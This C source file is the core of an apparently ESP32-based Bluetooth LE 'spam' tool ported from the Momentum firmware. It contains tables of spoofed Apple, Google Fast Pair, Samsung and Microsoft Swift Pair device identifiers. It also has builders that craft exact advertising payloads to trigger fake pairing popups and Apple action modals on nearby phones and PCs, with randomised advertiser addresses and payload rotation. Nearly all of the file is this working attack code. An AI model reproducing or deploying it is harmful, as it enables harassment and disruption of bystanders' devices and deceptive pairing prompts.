/*
 * triada_ble_core.c - pure C11 core of the triada_ble component.
 *
 * Contains the advertising payload tables and builders for every spam
 * mode, the payload/address rotation logic and the AD data helpers.
 * Compiles on a host PC (only stdint/stdbool/stddef/string/stdio used) and
 * is covered by tests/triada_ble. The ESP/NimBLE glue lives in
 * triada_ble_esp.c.
 *
 * Payload byte formats are ported from the Momentum firmware ble_spam
 * application (applications/main/ble_spam/ble_spam_payloads.h), which in
 * turn collects the well-known advertising formats used by Apple
 * Continuity, Google Fast Pair, Samsung Easy Setup and Microsoft Swift
 * Pair popups. All comments in English.
 *
 * Thread-safety: the rotation state below is guarded only by convention.
 * On the ESP it is driven exclusively from the spam task; host tests are
 * single-threaded. Do not call the build functions concurrently.
 */

#include "triada_ble.h"

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

/* ------------------------------------------------------------------ */
/* Payload tables                                                      */
/* ------------------------------------------------------------------ */

/* Apple Continuity ProximityPair device ids (big-endian on the air). */
typedef struct {
    uint16_t id;
    const char* label;
} apple_device_t;

static const apple_device_t s_apple_devices[] = {
    { 0x0E20, "AirPods Pro" },
    { 0x1420, "AirPods Pro 2" },
    { 0x2420, "AirPods Pro 2 USB-C" },
    { 0x2820, "AirPods 4 ANC" },
    { 0x2920, "AirPods 4" },
    { 0x2B20, "AirPods Max USB-C" },
    { 0x0A20, "AirPods Max" },
    { 0x0220, "AirPods" },
    { 0x0F20, "AirPods 2" },
    { 0x1320, "AirPods 3" },
    { 0x0055, "AirTag" },
    { 0x0030, "AirTag Hermes" },
    { 0x0620, "Beats Solo 3" },
    { 0x0B20, "Powerbeats Pro" },
    { 0x1120, "Beats Studio Buds" },
    { 0x1720, "Beats Studio Pro" },
    { 0x1220, "Beats Fit Pro" },
    { 0x2520, "Beats Solo 4" },
    { 0x1020, "Beats Flex" },
    { 0x0520, "Beats X" },
};

#define APPLE_DEVICE_COUNT (sizeof(s_apple_devices) / sizeof(s_apple_devices[0]))

/* Apple Continuity NearbyAction action ids + flags (action modals). */
typedef struct {
    uint8_t action;
    uint8_t flags;
    const char* label;
} apple_action_t;

static const apple_action_t s_apple_actions[] = {
    { 0x27, 0xC0, "AppleTV Connecting" },
    { 0x09, 0xC0, "Setup New iPhone" },
    { 0x02, 0xC0, "Transfer Phone Number" },
    { 0x1E, 0xC0, "AppleTV Color Balance" },
    { 0x2B, 0xC0, "AppleID for AppleTV" },
    { 0x2F, 0xC0, "Connect to other Device" },
    { 0x01, 0xC0, "Setup New AppleTV" },
    { 0x06, 0xC0, "Pair AppleTV" },
    { 0x20, 0xC0, "Join This AppleTV" },
    { 0x13, 0xC0, "AppleTV AutoFill" },
    { 0x0B, 0xC0, "HomePod Setup" },
    { 0x0D, 0xC0, "HomeKit AppleTV Setup" },
    { 0x05, 0xC0, "Apple Watch" },
    { 0x24, 0xC0, "Apple Vision Pro" },
    { 0x19, 0xC0, "AppleTV Audio Sync" },
    { 0x21, 0x40, "Software Update" },
    { 0x2E, 0xC0, "Unlock with Apple Watch" },
    { 0x25, 0xC0, "AirDrop Sidecar" },
    { 0x2C, 0xC0, "Vision Pro Setup" },
};

#define APPLE_ACTION_COUNT (sizeof(s_apple_actions) / sizeof(s_apple_actions[0]))

/* Build an action modal every 5th Apple payload (80% popups, 20% modals). */
#define APPLE_ACTION_PERIOD 5u

/* Google Fast Pair model ids (3 bytes, big-endian on the air). */
static const uint32_t s_fastpair_models[] = {
    0x72EF8D, 0x0E30C3, 0x00000D, 0x000007, 0x070000, 0x000008, 0x080000,
    0x000009, 0x090000, 0x00000B, 0x0A0000, 0x0B0000, 0x0C0000, 0x060000,
    0x000048, 0x000049, 0x480000, 0x490000, 0x000035, 0x350000, 0x001000,
    0x002000, 0x003000, 0x003001, 0x470000, 0xF00000, 0xF00400, 0x003B41,
    0x003D8A, 0x005BC3, 0x008F7D, 0x00A168, 0x00AA48, 0x00AA91, 0x00B727,
    0x00C95C, 0x00FA72, 0x0100F0, 0x011242, 0x013D8A, 0x01AA91, 0x01C95C,
    0x01E5CE, 0x01EEB4, 0x0200F0, 0x02AA91, 0x02C95C, 0x02D815, 0x02E2A9,
    0x035754, 0x035764, 0x038B91, 0x038F16, 0x039F8F, 0x03AA91, 0x03B716,
    0x03C95C, 0x03C99C, 0x03F5D4, 0x045754, 0x045764, 0x04AA91, 0x04C95C,
    0x050F0C, 0x052CC7, 0x0577B1, 0x057802, 0x0582FD, 0x058D08, 0x05A963,
};

#define FASTPAIR_MODEL_COUNT (sizeof(s_fastpair_models) / sizeof(s_fastpair_models[0]))

/* Microsoft Swift Pair advertised device names (<= 24 bytes after clamp). */
static const char* const s_swiftpair_names[] = {
    "Microsoft Arc Mouse",
    "Microsoft Surface Pro",
    "Microsoft Surface Go",
    "Microsoft Surface Duo",
    "Microsoft Surface Laptop",
    "Surface Headphones",
    "Surface Earbuds",
    "Surface Slim Pen",
    "Surface Precision Mouse",
    "Surface Mobile Mouse",
    "Xbox Wireless Controller",
    "Microsoft Bluetooth Keyboard",
    "Microsoft Bluetooth Mouse",
    "Bluetooth Keyboard",
    "Bluetooth Mouse",
    "Bluetooth Device",
};

#define SWIFTPAIR_NAME_COUNT (sizeof(s_swiftpair_names) / sizeof(s_swiftpair_names[0]))

/* Samsung Easy Setup Buds variants (3-byte color: R, G, B). */
typedef struct {
    uint8_t r;
    uint8_t g;
    uint8_t b;
    const char* label;
} samsung_buds_t;

static const samsung_buds_t s_samsung_buds[] = {
    { 0xEE, 0x7A, 0x0C, "Samsung Buds" },
    { 0xB8, 0xB9, 0x05, "Pure White Buds" },
    { 0xD3, 0x07, 0x04, "Black Buds" },
    { 0x39, 0xEA, 0x48, "Light Purple Buds2" },
    { 0x85, 0x01, 0x16, "Black Buds Live" },
    { 0x8E, 0x45, 0x03, "Pink Buds" },
    { 0x2C, 0x67, 0x40, "White & Black Buds2" },
    { 0x42, 0xC5, 0x19, "Red Buds Live" },
    { 0x12, 0x34, 0x56, "Ocean Blue Buds" },
    { 0x01, 0x17, 0x16, "Sleek Black Buds2" },
};

#define SAMSUNG_BUDS_COUNT (sizeof(s_samsung_buds) / sizeof(s_samsung_buds[0]))

/* Samsung Easy Setup Watch models. */
typedef struct {
    uint8_t id;
    const char* label;
} samsung_watch_t;

static const samsung_watch_t s_samsung_watches[] = {
    { 0x1A, "Samsung Watch" },
    { 0x01, "White Watch4 Classic 44m" },
    { 0x02, "Black Watch4 Classic 40m" },
    { 0x04, "Black Watch4 44mm" },
    { 0x05, "Silver Watch4 44mm" },
    { 0x11, "Black Watch5 44mm" },
    { 0x15, "Black Watch5 Pro 45mm" },
    { 0x16, "Gray Watch5 Pro 45mm" },
    { 0x1E, "Black Watch6 Classic 43m" },
    { 0x21, "Midnight Black Watch6" },
    { 0x30, "Black Galaxy Watch7 44mm" },
    { 0x41, "Titanium Black Watch Ultra" },
    { 0x60, "Black Galaxy Ring" },
};

#define SAMSUNG_WATCH_COUNT (sizeof(s_samsung_watches) / sizeof(s_samsung_watches[0]))

/* Alphabet for the RANDOM mode device names. */
static const char RANDOM_NAME_CHARS[] =
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";

/* ------------------------------------------------------------------ */
/* PRNG and rotation state                                             */
/* ------------------------------------------------------------------ */

typedef struct {
    uint32_t rng;               /* xorshift32 state                    */
    size_t apple_device_idx;    /* next ProximityPair device           */
    size_t apple_action_idx;    /* next NearbyAction                   */
    unsigned apple_step;        /* popup vs action-modal counter       */
    size_t google_idx;          /* next Fast Pair model                */
    size_t microsoft_idx;       /* next Swift Pair name                */
    size_t samsung_buds_idx;    /* next Buds color                     */
    size_t samsung_watch_idx;   /* next Watch model                    */
    unsigned samsung_step;      /* buds vs watch alternation           */
    unsigned all_slot;          /* mode slot for TRIADA_BLE_SPAM_ALL   */
    const char* last_label;     /* label of the last built payload     */
} core_state_t;

static core_state_t s_core = {
    0x1A2B3C4Du, /* deterministic default seed for host tests */
    0, 0, 0, 0, 0, 0, 0, 0, 0,
    NULL,
};

void triada_ble_core_seed(uint32_t seed)
{
    /* Reseeding also resets the rotation state, so a fixed seed always
     * reproduces the same payload sequence (used by the host tests). */
    memset(&s_core, 0, sizeof(s_core));
    s_core.rng = (seed != 0u) ? seed : 0x9E3779B9u;
}

/* xorshift32: tiny, deterministic, good enough for payload fuzz. */
static uint32_t core_rand(void)
{
    uint32_t x = s_core.rng;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    s_core.rng = x;
    return x;
}

/* Uniform-ish value in [0, bound); bound must be > 0. */
static uint32_t core_rand_range(uint32_t bound)
{
    return core_rand() % bound;
}

static void core_fill_rand(uint8_t* p, size_t n)
{
    while (n-- > 0) {
        *p++ = (uint8_t)core_rand();
    }
}

/* Static random advertiser address in NimBLE byte order:
 * val[0] is the LSB, val[5] the MSB; the two top MSB bits must be 0b11. */
static void core_gen_addr(uint8_t addr[6])
{
    core_fill_rand(addr, 6);
    addr[5] = (uint8_t)((addr[5] & 0x3Fu) | 0xC0u);
}

/* ------------------------------------------------------------------ */
/* Payload builders                                                    */
/* ------------------------------------------------------------------ */

/*
 * Apple Continuity ProximityPair ("new device" popup).
 *
 *   1E FF 4C 00                     manufacturer data, Apple (0x004C LE)
 *   07 19                           Continuity type 0x07, payload size 25
 *   07                              prefix: new-device popup
 *   ID_HI ID_LO                     device id, big-endian
 *   55                              status
 *   B1 B2 B3                        random battery level
 *   00 00                           color / reserved
 *   <16 random bytes>               random tail
 * Total: 31 bytes.
 */
static size_t build_apple_proximity(uint8_t* buf, size_t cap, uint16_t device_id)
{
    const size_t len = 31;
    uint8_t* p;

    if (buf == NULL || cap < len) {
        return 0;
    }
    p = buf;
    *p++ = 0x1E;
    *p++ = 0xFF;
    *p++ = 0x4C;
    *p++ = 0x00;
    *p++ = 0x07;
    *p++ = 0x19;
    *p++ = 0x07;
    *p++ = (uint8_t)(device_id >> 8);
    *p++ = (uint8_t)(device_id & 0xFF);
    *p++ = 0x55;
    core_fill_rand(p, 3);
    p += 3;
    *p++ = 0x00;
    *p++ = 0x00;
    core_fill_rand(p, 16);
    p += 16;
    return (size_t)(p - buf);
}

/*
 * Apple Continuity NearbyAction (action modal).
 *
 *   0A FF 4C 00                     manufacturer data, Apple (0x004C LE)
 *   0F 05                           Continuity type 0x0F, payload size 5
 *   FLAGS ACTION                    action flags + action id
 *   <3 random bytes>                auth tag
 * Total: 11 bytes.
 */
static size_t build_apple_action(uint8_t* buf, size_t cap, uint8_t action, uint8_t flags)
{
    const size_t len = 11;
    uint8_t* p;

    if (buf == NULL || cap < len) {
        return 0;
    }
    p = buf;
    *p++ = 0x0A;
    *p++ = 0xFF;
    *p++ = 0x4C;
    *p++ = 0x00;
    *p++ = 0x0F;
    *p++ = 0x05;
    *p++ = flags;
    *p++ = action;
    core_fill_rand(p, 3);
    p += 3;
    return (size_t)(p - buf);
}

/*
 * Google Fast Pair (service data for the FP service UUID 0xFE2C).
 *
 *   03 03 2C FE                     complete 16-bit service UUID list
 *   06 16 2C FE M2 M1 M0            service data: UUID + 3-byte model id
 *   02 0A TX                        TX power level, -100..+19 dBm
 * Total: 14 bytes.
 */
static size_t build_google_fastpair(uint8_t* buf, size_t cap, uint32_t model_id)
{
    const size_t len = 14;
    uint8_t* p;
    int8_t tx_power;

    if (buf == NULL || cap < len) {
        return 0;
    }
    p = buf;
    *p++ = 0x03;
    *p++ = 0x03;
    *p++ = 0x2C;
    *p++ = 0xFE;
    *p++ = 0x06;
    *p++ = 0x16;
    *p++ = 0x2C;
    *p++ = 0xFE;
    *p++ = (uint8_t)((model_id >> 16) & 0xFF);
    *p++ = (uint8_t)((model_id >> 8) & 0xFF);
    *p++ = (uint8_t)(model_id & 0xFF);
    *p++ = 0x02;
    *p++ = 0x0A;
    tx_power = (int8_t)((int32_t)core_rand_range(120) - 100);
    *p++ = (uint8_t)tx_power;
    return (size_t)(p - buf);
}

/*
 * Microsoft Swift Pair (manufacturer data, Microsoft 0x0006 LE).
 *
 *   LEN FF 06 00                    manufacturer data header
 *   03 00 80                        Swift Pair beacon, normal device flag
 *   <name bytes>                    UTF-8 device name, clamped to 24 bytes
 * Total: 7 + name_len bytes (<= 31).
 */
static size_t build_microsoft_swiftpair(uint8_t* buf, size_t cap, const char* name)
{
    size_t name_len;
    uint8_t* p;

    if (buf == NULL || cap < 7) {
        return 0;
    }
    name_len = strlen(name);
    if (name_len > 24) {
        name_len = 24;
    }
    if (cap < 7 + name_len) {
        name_len = cap - 7;
    }
    p = buf;
    *p++ = (uint8_t)(name_len + 6);
    *p++ = 0xFF;
    *p++ = 0x06;
    *p++ = 0x00;
    *p++ = 0x03;
    *p++ = 0x00;
    *p++ = 0x80;
    memcpy(p, name, name_len);
    p += name_len;
    return (size_t)(p - buf);
}

/*
 * Samsung Easy Setup Buds (manufacturer data, Samsung 0x0075 LE).
 *
 *   1B FF 75 00                     manufacturer data header
 *   42 09 81 02 14 15 03 21         Easy Setup record
 *   01 09 R G 01 B                  ...with the 3-byte buds color
 *   06 3C 94 8E 00 00 00 00 C7 00   record tail
 *   10 FF 75                        truncated trailing record (intentional,
 *                                   see README: Android pads it with zeros
 *                                   and only then shows the popup)
 * Total: 31 bytes.
 */
static size_t build_samsung_buds(uint8_t* buf, size_t cap, uint8_t r, uint8_t g, uint8_t b)
{
    const size_t len = 31;
    uint8_t* p;

    if (buf == NULL || cap < len) {
        return 0;
    }
    p = buf;
    *p++ = 0x1B;
    *p++ = 0xFF;
    *p++ = 0x75;
    *p++ = 0x00;
    *p++ = 0x42;
    *p++ = 0x09;
    *p++ = 0x81;
    *p++ = 0x02;
    *p++ = 0x14;
    *p++ = 0x15;
    *p++ = 0x03;
    *p++ = 0x21;
    *p++ = 0x01;
    *p++ = 0x09;
    *p++ = r;
    *p++ = g;
    *p++ = 0x01;
    *p++ = b;
    *p++ = 0x06;
    *p++ = 0x3C;
    *p++ = 0x94;
    *p++ = 0x8E;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0xC7;
    *p++ = 0x00;
    *p++ = 0x10;
    *p++ = 0xFF;
    *p++ = 0x75;
    return (size_t)(p - buf);
}

/*
 * Samsung Easy Setup Watch (manufacturer data, Samsung 0x0075 LE).
 *
 *   0E FF 75 00                     manufacturer data header
 *   01 00 02 00 01 01 FF 00 00 43   Easy Setup record
 *   WATCH_ID                        watch model id
 * Total: 15 bytes.
 */
static size_t build_samsung_watch(uint8_t* buf, size_t cap, uint8_t watch_id)
{
    const size_t len = 15;
    uint8_t* p;

    if (buf == NULL || cap < len) {
        return 0;
    }
    p = buf;
    *p++ = 0x0E;
    *p++ = 0xFF;
    *p++ = 0x75;
    *p++ = 0x00;
    *p++ = 0x01;
    *p++ = 0x00;
    *p++ = 0x02;
    *p++ = 0x00;
    *p++ = 0x01;
    *p++ = 0x01;
    *p++ = 0xFF;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x43;
    *p++ = watch_id;
    return (size_t)(p - buf);
}

/*
 * RANDOM: flags + random complete local name + random 16-bit service UUID.
 *
 *   02 01 06                        AD flags
 *   (1+NL) 09 <NL random chars>     complete local name, NL in [8, 22]
 *   03 03 LO HI                     complete 16-bit service UUID list
 * Total: 9 + NL bytes (<= 31).
 */
static size_t build_random(uint8_t* buf, size_t cap)
{
    size_t name_len;
    uint16_t uuid;
    uint8_t* p;
    size_t i;

    /* Layout: flags(3) + name struct(2+NL) + uuid struct(4) = 9 + NL.
     * NL in [8, 22] keeps the total within 31 bytes. */
    if (buf == NULL || cap < 17) { /* minimum: 9 + 8 */
        return 0;
    }
    name_len = 8u + (size_t)core_rand_range(15); /* 8..22 */
    if (cap < 9u + name_len) {
        name_len = cap - 9u;
    }
    p = buf;
    *p++ = 0x02;
    *p++ = 0x01;
    *p++ = 0x06;
    *p++ = (uint8_t)(name_len + 1);
    *p++ = 0x09;
    for (i = 0; i < name_len; i++) {
        *p++ = (uint8_t)RANDOM_NAME_CHARS[core_rand_range((uint32_t)(
            sizeof(RANDOM_NAME_CHARS) - 1u))];
    }
    uuid = (uint16_t)core_rand();
    *p++ = 0x03;
    *p++ = 0x03;
    *p++ = (uint8_t)(uuid & 0xFF);
    *p++ = (uint8_t)(uuid >> 8);
    return (size_t)(p - buf);
}

/* ------------------------------------------------------------------ */
/* Mode wrappers (advance the rotation state, set the label)           */
/* ------------------------------------------------------------------ */

static size_t build_apple_next(uint8_t* buf, size_t cap)
{
    unsigned step = s_core.apple_step++;

    if ((step % APPLE_ACTION_PERIOD) == APPLE_ACTION_PERIOD - 1u) {
        const apple_action_t* a = &s_apple_actions[s_core.apple_action_idx++ % APPLE_ACTION_COUNT];
        s_core.last_label = a->label;
        return build_apple_action(buf, cap, a->action, a->flags);
    }
    {
        const apple_device_t* d = &s_apple_devices[s_core.apple_device_idx++ % APPLE_DEVICE_COUNT];
        s_core.last_label = d->label;
        return build_apple_proximity(buf, cap, d->id);
    }
}

static size_t build_google_next(uint8_t* buf, size_t cap)
{
    uint32_t model = s_fastpair_models[s_core.google_idx++ % FASTPAIR_MODEL_COUNT];
    s_core.last_label = "Google FastPair";
    return build_google_fastpair(buf, cap, model);
}

static size_t build_microsoft_next(uint8_t* buf, size_t cap)
{
    const char* name = s_swiftpair_names[s_core.microsoft_idx++ % SWIFTPAIR_NAME_COUNT];
    s_core.last_label = name;
    return build_microsoft_swiftpair(buf, cap, name);
}

static size_t build_samsung_next(uint8_t* buf, size_t cap)
{
    unsigned step = s_core.samsung_step++;

    if ((step & 1u) == 0u) {
        const samsung_buds_t* b = &s_samsung_buds[s_core.samsung_buds_idx++ % SAMSUNG_BUDS_COUNT];
        s_core.last_label = b->label;
        return build_samsung_buds(buf, cap, b->r, b->g, b->b);
    }
    {
        const samsung_watch_t* w = &s_samsung_watches[s_core.samsung_watch_idx++ % SAMSUNG_WATCH_COUNT];
        s_core.last_label = w->label;
        return build_samsung_watch(buf, cap, w->id);
    }
}

/* ------------------------------------------------------------------ */
/* Public core API                                                     */
/* ------------------------------------------------------------------ */

size_t triada_ble_core_build_adv(triada_ble_spam_mode_t mode,
                                 uint8_t* buf,
                                 size_t cap,
                                 uint8_t rnd_addr[6])
{
    static const triada_ble_spam_mode_t all_cycle[] = {
        TRIADA_BLE_SPAM_APPLE,
        TRIADA_BLE_SPAM_GOOGLE,
        TRIADA_BLE_SPAM_SAMSUNG,
        TRIADA_BLE_SPAM_MICROSOFT,
        TRIADA_BLE_SPAM_RANDOM,
    };

    if (buf == NULL || cap == 0) {
        return 0;
    }
    if ((unsigned)mode >= (unsigned)TRIADA_BLE_SPAM_MODE_COUNT) {
        return 0;
    }
    if (rnd_addr != NULL) {
        core_gen_addr(rnd_addr);
    }

    switch (mode) {
    case TRIADA_BLE_SPAM_APPLE:
        return build_apple_next(buf, cap);
    case TRIADA_BLE_SPAM_GOOGLE:
        return build_google_next(buf, cap);
    case TRIADA_BLE_SPAM_SAMSUNG:
        return build_samsung_next(buf, cap);
    case TRIADA_BLE_SPAM_MICROSOFT:
        return build_microsoft_next(buf, cap);
    case TRIADA_BLE_SPAM_RANDOM:
        s_core.last_label = "Random Device";
        return build_random(buf, cap);
    case TRIADA_BLE_SPAM_ALL:
        /* Cycle the single modes; the address is generated by this call. */
        return triada_ble_core_build_adv(
            all_cycle[s_core.all_slot++ % (sizeof(all_cycle) / sizeof(all_cycle[0]))],
            buf, cap, NULL);
    default:
        return 0;
    }
}

const char* triada_ble_core_last_label(void)
{
    return (s_core.last_label != NULL) ? s_core.last_label : "";
}

size_t triada_ble_core_parse_name(const uint8_t* adv, size_t len, char* out, size_t cap)
{
    size_t best_off = 0;
    size_t best_len = 0;
    bool best_complete = false;
    size_t pos = 0;

    if (out == NULL || cap == 0) {
        return 0;
    }
    out[0] = '\0';
    if (adv == NULL || len == 0) {
        return 0;
    }

    /* Walk the AD structures; tolerate a truncated final structure. */
    while (pos < len) {
        uint8_t ad_len = adv[pos];
        if (ad_len == 0u) {
            break; /* zero-length structure: end of meaningful data */
        }
        if (pos + 1u + (size_t)ad_len > len) {
            break; /* truncated tail */
        }
        if (ad_len >= 2u) {
            uint8_t type = adv[pos + 1u];
            if (type == 0x08u || type == 0x09u) {
                bool complete = (type == 0x09u);
                /* Prefer the complete name; otherwise the first name wins. */
                if (best_len == 0u || (complete && !best_complete)) {
                    best_off = pos + 2u;
                    best_len = (size_t)ad_len - 1u;
                    best_complete = complete;
                }
            }
        }
        pos += 1u + (size_t)ad_len;
    }

    if (best_len == 0u) {
        return 0;
    }
    if (best_len > cap - 1u) {
        best_len = cap - 1u;
    }
    memcpy(out, &adv[best_off], best_len);
    out[best_len] = '\0';
    return best_len;
}

bool triada_ble_core_format_addr(const uint8_t addr[6], char* out, size_t cap)
{
    if (addr == NULL || out == NULL || cap < 18u) { /* "XX:XX:XX:XX:XX:XX\0" */
        return false;
    }
    snprintf(out, cap, "%02X:%02X:%02X:%02X:%02X:%02X",
             addr[5], addr[4], addr[3], addr[2], addr[1], addr[0]);
    return true;
}

const char* triada_ble_spam_mode_name(triada_ble_spam_mode_t mode)
{
    switch (mode) {
    case TRIADA_BLE_SPAM_APPLE:
        return "Apple";
    case TRIADA_BLE_SPAM_GOOGLE:
        return "Google";
    case TRIADA_BLE_SPAM_SAMSUNG:
        return "Samsung";
    case TRIADA_BLE_SPAM_MICROSOFT:
        return "Microsoft";
    case TRIADA_BLE_SPAM_RANDOM:
        return "Random";
    case TRIADA_BLE_SPAM_ALL:
        return "All";
    default:
        return "?";
    }
}
